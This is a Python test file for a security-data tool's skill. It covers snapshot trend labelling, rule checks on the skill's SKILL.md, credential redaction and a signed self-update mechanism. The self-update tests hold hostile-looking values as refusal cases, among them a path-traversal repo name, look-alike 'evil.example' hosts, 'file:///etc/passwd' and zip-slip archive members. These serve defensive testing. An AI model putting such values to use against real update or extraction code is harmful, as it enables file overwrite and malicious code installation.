        taken wins. Kept here so 'unchanged for old history' is checked, not asserted."""
        by = {}
        for r in recs:
            dd = r.get("stackDate")
            if dd and (dd not in by or (r.get("takenAt") or "") >= (by[dd].get("takenAt") or "")):
                by[dd] = r
        return by

    def strip(t):
        t = json.loads(json.dumps(t))
        t.pop("dataCurrency", None)
        for end in ("from", "to"):
            (t.get(end) or {}).pop("ldgRebuiltUtc", None)
        return t

    # --- (1) unstamped history is untouched ------------------------------------------------------
    unstamped = [_snap("2026-09-01", taken="2026-09-01T08:00:00Z"),
                 _snap("2026-09-01", assets=34300, taken="2026-09-01T20:00:00Z"),
                 _snap("2026-09-02", assets=34400), _snap("2026-09-04", assets=34500)]
    got, _ = m._usable_snapshots(unstamped)
    ref = old_rule(unstamped)
    check("unstamped history: the same points as the old per-date rule", sorted(got), sorted(ref))
    check("...holding the same records (last taken wins)",
          all(got[k] is ref[k] for k in ref), True)

    # --- (2) a stamped once-a-day history gives the same trend -------------------------------------
    daily = [_snap("2026-09-%02d" % dd, assets=34000 + 50 * dd) for dd in range(1, 8)]
    daily_st = [stamped(r, "%sT10:12:12Z" % r["stackDate"]) for r in daily]
    daily_st.insert(3, stamped(_snap("2026-09-03", assets=1, taken="2026-09-03T01:00:00Z"),
                               "2026-09-03T10:12:12Z"))   # an earlier re-run of the same rebuild
    daily.insert(3, _snap("2026-09-03", assets=1, taken="2026-09-03T01:00:00Z"))
    for since in (None, "2026-09-03"):
        check("daily stack, since=%s: stamped trend == unstamped trend" % since,
              strip(m.compute_trend(daily_st, since=since)), strip(m.compute_trend(daily, since=since)))
    t = m.compute_trend(daily_st)
    check("...and the endpoints name their rebuilds",
          ((t["from"].get("ldgRebuiltUtc") or {}).get("asset"), (t["to"].get("ldgRebuiltUtc") or {}).get("asset")),
          ("2026-09-01T10:12:12Z", "2026-09-07T10:12:12Z"))

    # --- (3a) a 4-hour stack: several genuine points on one date ------------------------------------
    four = [stamped(_snap("2026-09-10", assets=30000 + i, taken="2026-09-10T%02d:30:00Z" % (h + 1)),
                    "2026-09-10T%02d:00:00Z" % h) for i, h in enumerate((2, 6, 10))]
    pts, _ = m._usable_snapshots(four)
    check("three rebuilds on one date are three points", len(pts), 3)
    check("...labelled so they sort in time order", sorted(pts),
          ["2026-09-10 rebuild 2026-09-10T02:00:00Z", "2026-09-10 rebuild 2026-09-10T06:00:00Z",
           "2026-09-10 rebuild 2026-09-10T10:00:00Z"])
    t = m.compute_trend(four)
    check("...so a same-day trend is answerable, not insufficientHistory",
          (t.get("insufficientHistory"), t.get("dataPoints"), t.get("distinctStackDates")), (None, 3, 1))
    check("...comparing the first rebuild with the last",
          next(r["change"] for r in t["changes"] if r.get("kind") == "total" and r.get("name") == "assets"), 2)
    t = m.compute_trend(four, since="2026-09-10")
    check("a --since date still selects every point on that date", t.get("dataPoints"), 3)
    check("the insufficient-history refusal counts points too",
          m.compute_trend(four[:1]).get("dataPoints"), 1)

    # --- (3b) one rebuild on two dates is ONE point -----------------------------------------------------
    late = stamped(_snap("2026-09-11", assets=30002, taken="2026-09-11T00:40:00Z"), "2026-09-10T10:00:00Z")
    pts, _ = m._usable_snapshots([four[2], late])
    check("a snapshot after midnight, before that day's merge, is the same point", len(pts), 1)
    check("...so there is no manufactured flat segment to compare",
          m.compute_trend([four[2], late]).get("insufficientHistory"), True)
    check("...where the old rule saw two dates", len(old_rule([four[2], late])), 2)
    check("two snapshots of one rebuild on one date: one point, last taken wins",
          [r["totals"]["assets"] for r in m._usable_snapshots(
              [stamped(_snap("2026-09-12", assets=1, taken="2026-09-12T11:00:00Z"), "2026-09-12T10:00:00Z"),
               stamped(_snap("2026-09-12", assets=2, taken="2026-09-12T12:00:00Z"), "2026-09-12T10:00:00Z")])[0].values()],
          [2])
    mixed = [stamped(_snap("2026-09-13", assets=1, taken="2026-09-13T11:00:00Z"), "2026-09-13T10:00:00Z"),
             _snap("2026-09-13", assets=2, taken="2026-09-13T15:00:00Z")]
    check("a date with any unstamped record keeps the old rule (upgrade day)",
          [r["totals"]["assets"] for r in m._usable_snapshots(mixed)[0].values()], [2])
    check("a half-empty stamp is no stamp", m._rebuild_key({"ldgRebuiltUtc": {"asset": "x", "user": None}}), None)

    # --- (4) every history-reading output is labelled historical, never current ------------------------
    for label, t in (("computed", m.compute_trend(daily_st)), ("insufficient", m.compute_trend(daily_st[:1])),
                     ("unverifiable", m.compute_trend([_snap("2026-09-01", coverage=False), _snap("2026-09-02")]))):
        c = t.get("dataCurrency") or {}
        check("trend (%s) is historical, with its range" % label,
              (c.get("class"), c.get("source"), bool(c.get("from")), bool(c.get("to"))),
              ("historical", "local snapshots", True, True))
    check("an empty history is still historical, not current",
          m.compute_trend([]).get("dataCurrency", {}).get("class"), "historical")

    tmp = tempfile.mkdtemp(prefix="hist-", dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    path = os.path.join(tmp, "snaps.jsonl")
    with open(path, "w", encoding="utf-8") as f:
        for r in daily_st:
            f.write(json.dumps(r) + "\n")
    s = m.snapshots_summary(path)
    check("snapshots list is historical, oldest to newest",
          (s["dataCurrency"]["class"], s["dataCurrency"]["from"], s["dataCurrency"]["to"]),
          ("historical", "2026-09-01", "2026-09-07"))
    check("...and counts the records that carry a rebuild stamp", s["withRebuildStamp"], len(daily_st))

    monkeypatch.setattr(m, "load_snapshots", lambda *a_, **k: (list(four), []))
    monkeypatch.setattr(m, "load_alerts", lambda: [])
    v = m._current_alert_verdict()
    check("an alert verdict is historical (the latest SNAPSHOT, not the stack now)",
          v.get("dataCurrency", {}).get("class"), "historical")
    check("...and its window counts points: two same-day rebuilds are a 0-day window",
          (v["window"].get("dataPoints"), v["window"].get("days")), (2, 0))

    # --- snapshot records carry the rebuild they measured -----------------------------------------
    cur = {"class": "current", "ldgRebuiltUtc": {"asset": "2026-09-24T10:12:12Z", "user": "2026-09-24T10:12:12Z"}}
    dig = {"generated": "digest", "stack": "s.example", "metrics": {"metrics": {"date": "2026-09-24"}}}
    rec = m.snapshot_record(dict(dig, dataCurrency=cur))
    check("a snapshot records its rebuild", rec.get("ldgRebuiltUtc"), cur["ldgRebuiltUtc"])
    rec = m.snapshot_record(dict(dig, dataCurrency={"class": "unknown", "reason": "rebuilt mid-query"}))
    check("an unknown stamp is recorded as unknown, never guessed",
          ("ldgRebuiltUtc" in rec, rec.get("ldgRebuildUnknown")), (False, "rebuilt mid-query"))
    check("a digest with no currency block writes neither key",
          sorted(k for k in m.snapshot_record(dig) if k.startswith("ldgRebuil")), [])

    # --- trend --name-entities: live names stamped like any LDG read --------------------------------
    monkeypatch.setattr(m, "ldg_rebuild",
                        lambda: {"asset": {"rebuiltUtc": "2026-09-24T10:12:12Z", "dagRunId": "d"},
                                 "user": {"rebuiltUtc": "2026-09-24T10:12:12Z", "dagRunId": "d"}})

    def fake_name(diff, limit=None):
        diff["names"] = {"abc": "HOST1"}
    monkeypatch.setattr(m, "name_entities", fake_name)
    ent = {"comparable": True, "scope": "asset:Risk_Score:top:5"}
    monkeypatch.setattr(m, "load_snapshots",
                        lambda *a_, **k: ([dict(daily_st[0], entities=ent), dict(daily_st[-1], entities=ent)], []))

    class TA:
        since = metric = table = by = format = out = None
        name_entities = True
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_trend(TA())
    tout = json.loads(buf.getvalue())
    sec = (tout.get("dataCurrency", {}).get("sections") or {}).get("entities.names") or {}
    check("trend --name-entities stays historical overall", tout["dataCurrency"]["class"], "historical")
    check("...while the live names are stamped current", (sec.get("class"), bool(sec.get("ldgRebuiltUtc"))),
          ("current", True))

    # --- metrics add --derived: the baseline is a live measurement ---------------------------------------
    monkeypatch.setattr(m, "add_metric", lambda *a_, **k: ({"name": "kev", "table": "asset"}, None))
    monkeypatch.setattr(m, "measure_metric", lambda rec_: {"name": "kev", "ok": True, "count": 455})
    monkeypatch.setattr(m, "load_metrics", lambda: [{"name": "kev"}])

    class MA:
        metrics_cmd, name, label, table, where, smart_label, derived = "add", "kev", "KEV", "asset", None, None, True
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_metrics(MA())
    check("a derived metric's baseline is stamped current",
          json.loads(buf.getvalue()).get("dataCurrency", {}).get("class"), "current")

    # --- reports say which kind of data they show -----------------------------------------------------------
    one = "2026-09-24T10:12:12Z"
    check("report line, current", m._currency_line({"dataCurrency": {"class": "current",
                                                     "ldgRebuiltUtc": {"asset": one, "user": one}}}),
          "Data as of 2026-09-24 10:12 UTC (latest Meridian rebuild)")
    check("report line, split tables", m._currency_line({"dataCurrency": {"class": "current",
                                                          "ldgRebuiltUtc": {"asset": one, "user": "2026-09-23T10:11:24Z"}}}),
          "Assets as of 2026-09-24 10:12 UTC; Users as of 2026-09-23 10:11 UTC")
    check("report line, historical", m._currency_line({"dataCurrency": {"class": "historical",
                                                        "source": "local snapshots", "from": "2026-09-01", "to": "2026-09-24"}}),
          "Historical · local snapshots, 2026-09-01 to 2026-09-24")
    check("report line, unknown says so", m._currency_line({"dataCurrency": {"class": "unknown", "reason": "HTTP 403"}}),
          "Data currency could not be confirmed: HTTP 403")
    check("an input with no currency block says so, not nothing", m._currency_line({"rows": []}),
          "Data currency not recorded in this input")
    sub, _, _ = m._trend_html({"generated": "trend", "insufficientHistory": True, "snapshotsRead": 1})
    check("a trend report's subtitle leads with Historical", sub.startswith("Historical"), True)

    tmp = tempfile.mkdtemp(prefix="hist-report-", dir=tmp_path)
    inp = os.path.join(tmp, "in.json")
    with open(inp, "w", encoding="utf-8") as f:
        json.dump({"table": "asset", "field": "Risk_Score", "matchedAtThreshold": 1, "totalInTail": 1,
                   "top": [{"Asset_Name": "X"}],
                   "dataCurrency": {"class": "current", "ldgRebuiltUtc": {"asset": one}}}, f)

    class R:
        input, out, title, date, html = [inp], os.path.join(tmp, "r.html"), "T", "2026-09-24", True
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    m.cmd_report(R())
    html = open(os.path.join(tmp, "r.html"), encoding="utf-8").read()
    check("the rendered report carries the currency line",
          "Data as of 2026-09-24 10:12 UTC (latest Meridian rebuild)" in html, True)


CURRENCY_RULES = (
    # (what the assertion protects, text that must survive, whitespace-normalised)
    ("the connected template carries the rebuild", "data as of **{rebuiltUtc}** (latest Meridian rebuild)"),
    ("...and says what to write when it's unknown", "(data currency could not be confirmed: {reason})"),
    ("...and names it the baseline for later answers", "baseline every later answer's rebuild is compared against"),
    ("rule 1: stamp every data answer", "**Stamp every data answer**"),
    ("...in the approved label form", "_Data as of 2026-09-24 10:12 UTC (latest Meridian rebuild) · company.meridian-cyderes.com_"),
    ("...UTC spelled out", "`UTC` spelled out"),
    ("...never relative", 'Never write "2 hours ago"'),
    ("...never local time", "never convert to local time"),
    ("...split tables give both times", "With `mergersSplit`, give both times"),
    ("...a failed newest rebuild is said", "With `lastRebuildFailed`"),
    ("...unknown is said as unknown", '**"Data currency could not be confirmed"**'),
    ("...and never replaced by the query time", "never put the query time in its place"),
    ("rule 2: historical labelled at the point of use", "**Label historical data every time it's used, where it's used**"),
    ("...with one consistent marker", "**🕘 Historical**"),
    ("...covering the sections map", "every path listed in `dataCurrency.sections`"),
    ("...and mixed answers label each part", "Label each part of an answer that mixes current and historical data"),
    ("rule 3: a rebuild between answers is said first", "say so **before** the new answer"),
    ("...and earlier figures become superseded", "**superseded**"),
    ("...and are referred to with their rebuild", "Meridian has rebuilt since"),
    # Added after eval 26's first run (2026-09-24): the follow-up re-ran one count, then quoted the
    # earlier answer's all-server percentage beside it -- a share built from one re-run part and one
    # superseded part, unlabelled. Every raw count was handled correctly; the derived figure was not.
    ("...and so are shares and comparisons derived from them", "**That includes anything derived from them.**"),
    ("...even when one of their parts was re-run", "even when one of its parts has since been re-run"),
    ("rule 4: never mix rebuilds in one figure", "**Never derive one figure from two rebuilds.**"),
    ("rule 5: asof before reusing earlier rows", "**Before answering from Meridian rows already in the conversation, run `meridian.py asof`**"),
    ("rule 6: a straddled query is not an answer", "**`rebuildDuringQuery: true` is not an answer.**"),
    ("rule 7: api output is currency-unknown", "**`api` output carries no stamp.**"),
    ("the 30-day average arrow is labelled historical", "The 30-day average is **historical**, so label it"),
    ("the verb table routes to asof", "`meridian.py asof`: one call. If the rebuild moved"),
)


def test_currency_routing(m):
    """SKILL.md carries the data-currency rules, and its labels match what the code produces.

    Phase 3 of design/data-currency.md. SKILL.md is prose the model follows, so no behaviour test can
    notice a rule being dropped from it -- the same gap test_alert_routing and test_hr_routing exist
    for. CLAUDE.md warns that a guard authored alongside the rules it guards proves little on its own,
    so each entry in CURRENCY_RULES was also shown to FAIL with its text deleted from a copy of
    SKILL.md (recorded in the PR). Matched whitespace-normalised: these are rules, not a display
    template, so a reflow must not fail the build.

    The label cross-check is the other half: if SKILL.md told the model to write one form and the
    report or `asof` printed another, a user would see two "as of" lines disagree about the same data.
    """
    flat = " ".join(open(SKILL_MD, encoding="utf-8").read().split())
    check("SKILL.md has the data-currency section", "### 4.1 Current or historical: say which, every time" in flat, True)
    for what, text in CURRENCY_RULES:
        check(what, " ".join(text.split()) in flat, True)
    one = "2026-09-24T10:12:12Z"
    check("the label form SKILL.md prescribes is the one asof/reports print",
          m.currency_label_utc(one) in flat and
          m._currency_line({"dataCurrency": {"class": "current", "ldgRebuiltUtc": {"asset": one, "user": one}}}) in flat,
          True)
    hist = m._currency_line({"dataCurrency": {"class": "historical", "source": "local snapshots",
                                              "from": "2026-09-01", "to": "2026-09-24"}})
    check("...and the historical form matches too", hist in flat, True)
    ref = " ".join(open(os.path.join(os.path.dirname(SKILL_MD), "references", "scripts.md"),
                        encoding="utf-8").read().split())
    check("scripts.md documents asof and dataCurrency",
          "`asof` — **when the LDG was last rebuilt" in ref and "carries `dataCurrency`" in ref, True)


@pytest.mark.live
def test_live_connectors():
    proc = subprocess.run([sys.executable, MERIDIAN_PY, "connectors"],
                          capture_output=True, text=True, timeout=120)
    out = json.loads(proc.stdout)
    s = out.get("summary", {})
    check("profiles endpoint readable", out.get("fetched", {}).get("profiles"), "ok")
    check("ingestion endpoint readable", out.get("fetched", {}).get("ingestion"), "ok")
    check("connector rows match the tally", len(out.get("connectors", [])), s.get("connectorsEnabled"))
    check("health tally sums to the row count",
          s.get("healthy", 0) + s.get("degraded", 0) + s.get("failing", 0) + s.get("idle", 0),
          s.get("connectorsEnabled"))
    check("every row has a health verdict",
          all(c.get("health") in ("ok", "degraded", "failing", "idle") for c in out.get("connectors", [])), True)
    check("summary has a one-line message", bool(s.get("message")), True)
    # The profile endpoint returns connector credentials; none of it may survive extraction.
    blob = json.dumps(out)
    for leak in ("password", "field_metadata", "api_token", "field_display", "gAAAAA"):
        check("no %r in live output" % leak, leak in blob, False)


# --- Test-only release signing ------------------------------------------------------------------
#
# Fixtures are signed with `cryptography`'s Ed25519, a reference implementation that shares nothing
# with meridian.py's hand-written verifier, so a shared arithmetic mistake cannot make both agree on
# a wrong answer. The seeds are public constants, so these keys sign NOTHING real:
# test_release_signing asserts no shipped key is one of them.
_TEST_SEEDS = {"a": bytes(range(32)), "b": bytes(range(32, 64)), "c": bytes(range(64, 96))}


def _t_sign(seed, msg):
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
    key = Ed25519PrivateKey.from_private_bytes(seed)
    return key.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw), key.sign(msg)


def _t_verifies(public_key, msg, signature):
    from cryptography.exceptions import InvalidSignature
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PublicKey
    try:
        Ed25519PublicKey.from_public_bytes(public_key).verify(signature, msg)
        return True
    except InvalidSignature:
        return False


def _t_str(b):
    return len(b).to_bytes(4, "big") + b


def _t_pub_blob(seed):
    return _t_str(b"ssh-ed25519") + _t_str(_t_sign(seed, b"")[0])


def _t_pub_line(name):
    import base64
    return "ssh-ed25519 %s meridiancs-TEST-key-%s" % (
        base64.b64encode(_t_pub_blob(_TEST_SEEDS[name])).decode("ascii"), name)


def _t_sshsig(name, message, namespace="meridiancs-release", hash_alg="sha512", sig_type=b"ssh-ed25519",
              version=1, tamper_sig=False):
    """An armored SSHSIG block signed by test key `name`, written from PROTOCOL.sshsig directly."""
    import base64
    seed = _TEST_SEEDS[name]
    signed = (b"SSHSIG" + _t_str(namespace.encode()) + _t_str(b"") + _t_str(hash_alg.encode())
              + _t_str(hashlib.new(hash_alg, message).digest()))
    raw = _t_sign(seed, signed)[1]
    if tamper_sig:
        raw = raw[:10] + bytes([raw[10] ^ 1]) + raw[11:]
    body = (b"SSHSIG" + version.to_bytes(4, "big") + _t_str(_t_pub_blob(seed))
            + _t_str(namespace.encode()) + _t_str(b"") + _t_str(hash_alg.encode())
            + _t_str(_t_str(sig_type) + _t_str(raw)))
    b64 = base64.b64encode(body).decode("ascii")
    return ("-----BEGIN SSH SIGNATURE-----\n%s\n-----END SSH SIGNATURE-----\n"
            % "\n".join(b64[i:i + 70] for i in range(0, len(b64), 70)))


def _su_sign(path, key="a"):
    """Write `path`.sig, signed by test key `key` (None: remove any signature)."""
    if key is None:
        if os.path.exists(path + ".sig"):
            os.remove(path + ".sig")
        return
    with open(path, "rb") as f:
        block = _t_sshsig(key, f.read())
    with open(path + ".sig", "w", encoding="ascii", newline="\n") as f:
        f.write(block)


def _su_fetch(pkg):
    """A stand-in for _download_asset serving `pkg`, and `pkg`.sig for the signature URL."""
    def _f(url, dest):
        shutil.copyfile(pkg + ".sig" if url.endswith(".sig") else pkg, dest)
        return os.path.getsize(dest)
    return _f


def _su_package(root, version, entry_body=None, extra=None, prefix="meridiancs/", sign="a"):
    """Build a minimal but REAL skill package zip at `root`, and return its path.

    Minimal on purpose: the tests here are about the update machinery, and building the actual
    package would need a clean tree. `scripts/meridian.py` is a stub that answers --help, because
    that is precisely what apply_update's smoke test runs. It is signed by test key `sign` (the one
    _su_env makes the module trust) into `<path>.sig`; None leaves it unsigned.
    """
    import zipfile
    body = entry_body if entry_body is not None else (
        "import argparse\n"
        "p = argparse.ArgumentParser()\n"
        "p.add_argument('--marker')\n"
        "p.parse_args()\n")
    path = os.path.join(root, "meridiancs.v%s.skill.zip" % version)
    members = {
        prefix + "SKILL.md": "# stub skill %s\n" % version,
        prefix + "scripts/meridian.py": body,
        prefix + "VERSION.json": json.dumps({"schema": 1, "version": version, "commit": "deadbeef"}),
    }
    members.update(extra or {})
    with zipfile.ZipFile(path, "w") as z:
        for name, content in members.items():
            z.writestr(name, content)
    _su_sign(path, sign)
    return path


def _su_install(root, version):
    """A directory that looks like a real packaged install: version-stamped, no repo, no CLAUDE.md."""
    d = os.path.join(root, "skills", "meridiancs")
    os.makedirs(os.path.join(d, "scripts"))
    with open(os.path.join(d, "VERSION.json"), "w", encoding="utf-8") as f:
        json.dump({"schema": 1, "version": version, "commit": "cafe1234"}, f)
    with open(os.path.join(d, "SKILL.md"), "w", encoding="utf-8") as f:
        f.write("# installed %s\n" % version)
    with open(os.path.join(d, "scripts", "meridian.py"), "w", encoding="utf-8") as f:
        f.write("print('old')\n")
    return d


def _su_env(monkeypatch, m, install_dir, tmp):
    """Point the module's install/config globals at a temp tree.

    Everything here is a module global read at call time, so patching them is enough -- and it is
    mandatory: without it these tests would rewrite the operator's own ~/.meridian/.updatecheck and,
    far worse, run install_markers() against the real working tree.
    """
    cfg = os.path.join(tmp, "dot-meridian")
    real = os.path.realpath(install_dir)
    # Trust test key "a" only. The real keys sign real releases; nothing here may depend on them.
    for name, value in (("RELEASE_SIGNING_KEYS", (_t_pub_line("a"),)), ("INSTALL_DIR", install_dir),
                        ("INSTALL_REAL", real), ("VERSION_PATH", os.path.join(real, "VERSION.json")),
                        ("CFG_DIR", cfg), ("CFG_PATH", os.path.join(cfg, "config.json")),
                        ("UPDATE_CHECK_PATH", os.path.join(cfg, ".updatecheck"))):
        monkeypatch.setattr(m, name, value)


def test_selfupdate(m, monkeypatch):

    # --- version parsing: never a guess -------------------------------------------------------
    for s, want in [("2.16.1", (2, 16, 1)), ("v2.16.1", (2, 16, 1)), (" 2.0.0 ", (2, 0, 0)),
                    ("2.16", None), ("2.16.1-rc1", None), ("v2.16.1.1", None), ("", None),
                    (None, None), ("latest", None), (2, None)]:
        check("parse_version(%r)" % s, m.parse_version(s), want)

    # --- repo pinning: selects a repo ON github.com, cannot introduce a host ------------------
    for val, want in [("jwood25/meridiancs", "jwood25/meridiancs"), ("cyderes/meridian-cs", "cyderes/meridian-cs"),
                      ("owner", None), ("a/b/c", None), ("../evil", None),
                      ("https://evil.example/x", None), ("owner/name?x=1", None),
                      ("owner name/repo", None), ("/leading", None)]:
        monkeypatch.setenv("MERIDIAN_UPDATE_REPO", val)
        check("update_repo(%r)" % val, m.update_repo(), want)
    monkeypatch.delenv("MERIDIAN_UPDATE_REPO", raising=False)

    # The CONSTANT is what ships, and an empty one is a build that can never update itself:
    # self-update only works from a copy that already knows where to look, so shipping it blank
    # costs every user a second manual upgrade later. Asserted because nothing else would notice --
    # the feature would report `disabled` forever, which reads as a deliberate setting rather than
    # an omission. That is exactly how it shipped from v2.17.0 through v2.23.0.
    check("UPDATE_REPO is pinned to a repo", bool(m.UPDATE_REPO), True)
    check("... to a valid owner/name pair", bool(m.UPDATE_REPO_RE.match(m.UPDATE_REPO)), True)
    check("... which update_repo() returns with no override", m.update_repo(), m.UPDATE_REPO)
    # An EMPTY override is not an override: it falls through to the constant rather than switching
    # the feature off. MERIDIAN_NO_AUTOUPDATE is the off switch; this variable only redirects.
    monkeypatch.setenv("MERIDIAN_UPDATE_REPO", "")
    check("an empty override falls back to the constant", m.update_repo(), m.UPDATE_REPO)
    monkeypatch.delenv("MERIDIAN_UPDATE_REPO", raising=False)

    # --- host allowlist: the one gate between a release URL and executing its contents --------
    for url, ok in [("https://api.github.com/repos/a/b/releases/latest", True),
                    ("https://github.com/a/b/releases/download/v1.0.0/x.skill.zip", True),
                    ("https://objects.githubusercontent.com/blob/1", True),
                    ("https://release-assets.githubusercontent.com/x", True),
                    ("http://github.com/a/b", False),                    # no TLS
                    ("https://github.com.evil.example/a/b", False),      # suffix trick
                    ("https://githubusercontent.com.evil.example/x", False),
                    ("https://evil.example/github.com/x", False),
                    ("file:///etc/passwd", False), ("", False)]:
        check("_github_host(%r)" % url[:44], bool(m._github_host(url)), ok)

    with tempfile.TemporaryDirectory() as tmp:
        install = _su_install(tmp, "2.16.1")
        _su_env(monkeypatch, m, install, tmp)
        monkeypatch.setenv("MERIDIAN_UPDATE_REPO", "jwood25/meridiancs-public")
        monkeypatch.delenv("MERIDIAN_NO_AUTOUPDATE", raising=False)
        # --- opt-out -------------------------------------------------------------------
        check("no config file is not an opt-out", m.autoupdate_disabled(), None)
        os.makedirs(m.CFG_DIR, exist_ok=True)
        with open(m.CFG_PATH, "w", encoding="utf-8") as f:
            json.dump({"fqdn": "x.example", "api_token": "t", "autoupdate": False}, f)
        check("config autoupdate:false opts out", bool(m.autoupdate_disabled()), True)
        check("... and check_update reports disabled", m.check_update()["state"], "disabled")
        with open(m.CFG_PATH, "w", encoding="utf-8") as f:
            json.dump({"fqdn": "x.example", "api_token": "t"}, f)
        monkeypatch.setenv("MERIDIAN_NO_AUTOUPDATE", "1")
        check("env kill switch opts out", bool(m.autoupdate_disabled()), True)
        monkeypatch.setenv("MERIDIAN_NO_AUTOUPDATE", "0")
        check("MERIDIAN_NO_AUTOUPDATE=0 does not", m.autoupdate_disabled(), None)
        monkeypatch.delenv("MERIDIAN_NO_AUTOUPDATE", raising=False)

        # --- install markers: any ONE of them vetoes an apply --------------------------
        check("a stamped package has no markers", m.install_markers(), [])
        for marker, mk in (("CLAUDE.md", lambda: open(os.path.join(install, "CLAUDE.md"), "w").close()),
                           (".git", lambda: os.makedirs(os.path.join(install, ".git")))):
            mk()
            check("%s alone blocks an update" % marker,
                  any(marker in r for r in m.install_markers()), True)
            p = os.path.join(install, marker)
            (shutil.rmtree if os.path.isdir(p) else os.remove)(p)
        check("markers clear again", m.install_markers(), [])
        os.rename(m.VERSION_PATH, m.VERSION_PATH + ".hidden")
        check("an unstamped copy is never updated",
              any("VERSION.json" in r for r in m.install_markers()), True)
        check("... and check_update calls it dev", m.check_update()["state"], "dev")
        os.rename(m.VERSION_PATH + ".hidden", m.VERSION_PATH)
        with open(m.VERSION_PATH, "w", encoding="utf-8") as f:
            json.dump({"schema": 1, "version": "latest"}, f)   # unusable stamp
        check("an uncomparable version is not usable",
              any("no usable version" in r for r in m.install_markers()), True)
        with open(m.VERSION_PATH, "w", encoding="utf-8") as f:
            json.dump({"schema": 1, "version": "2.16.1", "commit": "cafe1234"}, f)

        # --- states -------------------------------------------------------------------
        def fake(version, url="https://github.com/o/r/releases/download/v%s/meridiancs.v%s.skill.zip"):
            def _f(repo):
                asset = url % (version, version) if "%s" in url else url
                return {"version": version, "tag": "v" + version,
                        "assetName": "meridiancs.v%s.skill.zip" % version,
                        "assetUrl": asset, "assetSize": 1234, "sigUrl": asset + ".sig"}
            return _f

        monkeypatch.setattr(m, "latest_release", fake("2.17.0"))
        r = m.check_update(force=True)
        check("newer release -> outdated", r["state"], "outdated")
        check("... names both versions", (r["installedVersion"], r["latestVersion"]), ("2.16.1", "2.17.0"))
        monkeypatch.setattr(m, "latest_release", fake("2.16.1"))
        check("same version -> current", m.check_update(force=True)["state"], "current")
        monkeypatch.setattr(m, "latest_release", fake("2.15.0"))
        r = m.check_update(force=True)
        check("older release -> ahead, never a downgrade", r["state"], "ahead")

        # The rule this whole feature rests on: a failed check is `unknown`, NOT `current`.
        def boom(repo):
            raise OSError("[Errno 11001] getaddrinfo failed")
        monkeypatch.setattr(m, "latest_release", boom)
        r = m.check_update(force=True)
        check("an unreachable check is unknown", r["state"], "unknown")
        check("... and never claims to be up to date", "up to date" in r["message"].lower(), False)
        check("... and carries the reason", "getaddrinfo" in r.get("detail", ""), True)

        # --- cache: cheap at launch, but a failure re-checks sooner --------------------
        monkeypatch.setattr(m, "latest_release", fake("2.17.0"))
        m.check_update(force=True)
        calls = []
        def counted(repo):
            calls.append(repo)
            return fake("2.17.0")(repo)
        monkeypatch.setattr(m, "latest_release", counted)
        r = m.check_update()
        check("a warm cache makes no network call", (r["checkedVia"], len(calls)), ("cache", 0))
        check("... and still reports outdated", r["state"], "outdated")
        check("force bypasses the cache", m.check_update(force=True)["checkedVia"], "network")
        calls[:] = []
        r = m.check_update(now=time.time() + m.UPDATE_CHECK_INTERVAL + 1)
        check("a stale cache re-checks", (r["checkedVia"], len(calls)), ("network", 1))
        # A cached `unknown` must not suppress the check for a day.
        monkeypatch.setattr(m, "latest_release", boom)
        m.check_update(force=True)
        monkeypatch.setattr(m, "latest_release", counted)
        calls[:] = []
        r = m.check_update(now=time.time() + m.UPDATE_RETRY_INTERVAL + 1)
        check("a cached failure retries within the day", (r["checkedVia"], r["state"]),
              ("network", "outdated"))
        check("... having actually asked", len(calls), 1)

        # --- package validation: refuse anything that is not this skill ----------------
        import zipfile
        good = _su_package(tmp, "2.17.0")
        with zipfile.ZipFile(good) as zf:
            check("a well-formed package validates",
                  m._validate_package(zf, "2.17.0").get("version"), "2.17.0")

        def refuses(label, path, want_version="2.17.0", fragment=None):
            with zipfile.ZipFile(path) as zf:
                try:
                    m._validate_package(zf, want_version)
                    check(label, "accepted", "refused")
                except ValueError as e:
                    check(label, "refused", "refused")
                    if fragment:
                        check("  ... says why (%s)" % fragment, fragment in str(e), True)

        refuses("a version-mismatched package is refused", good, "2.18.0", "refusing the mismatch")
        refuses("a zip-slip member is refused",
                _su_package(tmp, "9.0.1", extra={"meridiancs/../../evil.py": "x"}), "9.0.1",
                "not a safe relative path")
        refuses("a backslash-escaping member is refused",
                _su_package(tmp, "9.0.2", extra={"meridiancs/..\\..\\evil.py": "x"}), "9.0.2",
                "not a safe relative path")
        refuses("a member outside the prefix is refused",
                _su_package(tmp, "9.0.3", extra={"elsewhere/evil.py": "x"}), "9.0.3", "is outside")
        # Missing required members: built by hand so the required file is genuinely absent.
        for miss in ("SKILL.md", "scripts/meridian.py", "VERSION.json"):
            path = os.path.join(tmp, "missing-%s.skill.zip" % miss.replace("/", "-"))
            with zipfile.ZipFile(path, "w") as z:
                for name, content in (("SKILL.md", "#"), ("scripts/meridian.py", "pass"),
                                      ("VERSION.json", '{"schema":1,"version":"9.0.4"}')):
                    if name != miss:
                        z.writestr("meridiancs/" + name, content)
            refuses("a package with no %s is refused" % miss, path, "9.0.4")

        # --- apply: staged, smoke-tested, swapped -------------------------------------
        def local_download(url, dest, src=None):
            return _su_fetch(src)(url, dest)

        monkeypatch.setattr(m, "latest_release", fake("2.17.0"))
        monkeypatch.setattr(m, "_download_asset", lambda url, dest: local_download(url, dest, good))
        res = m.apply_update(m.check_update(force=True))
        check("apply reports the new version", (res["applied"], res["toVersion"]),
              (True, "2.17.0"))
        check("... and the version it replaced", res["fromVersion"], "2.16.1")
        check("... and warns the instructions lag the scripts",
              "new session" in res["note"], True)
        check("the stamp on disk is the new version",
              m.installed_version().get("version"), "2.17.0")
        check("the new SKILL.md landed",
              "stub skill 2.17.0" in open(os.path.join(install, "SKILL.md"), encoding="utf-8").read(),
              True)
        check("the old tree is not left behind",
              os.path.exists(m.INSTALL_REAL + ".previous"), False)
        check("no staging directory is left behind",
              [d for d in os.listdir(os.path.dirname(m.INSTALL_REAL))
               if d.startswith(m.UPDATE_STAGING_PREFIX)], [])
        check("the next check reads current from cache",
              m.check_update()["state"], "current")

        # --- rollback: a package that cannot run must not replace a working one ----
        broken = _su_package(tmp, "2.18.0", entry_body="def (:\n")   # syntax error
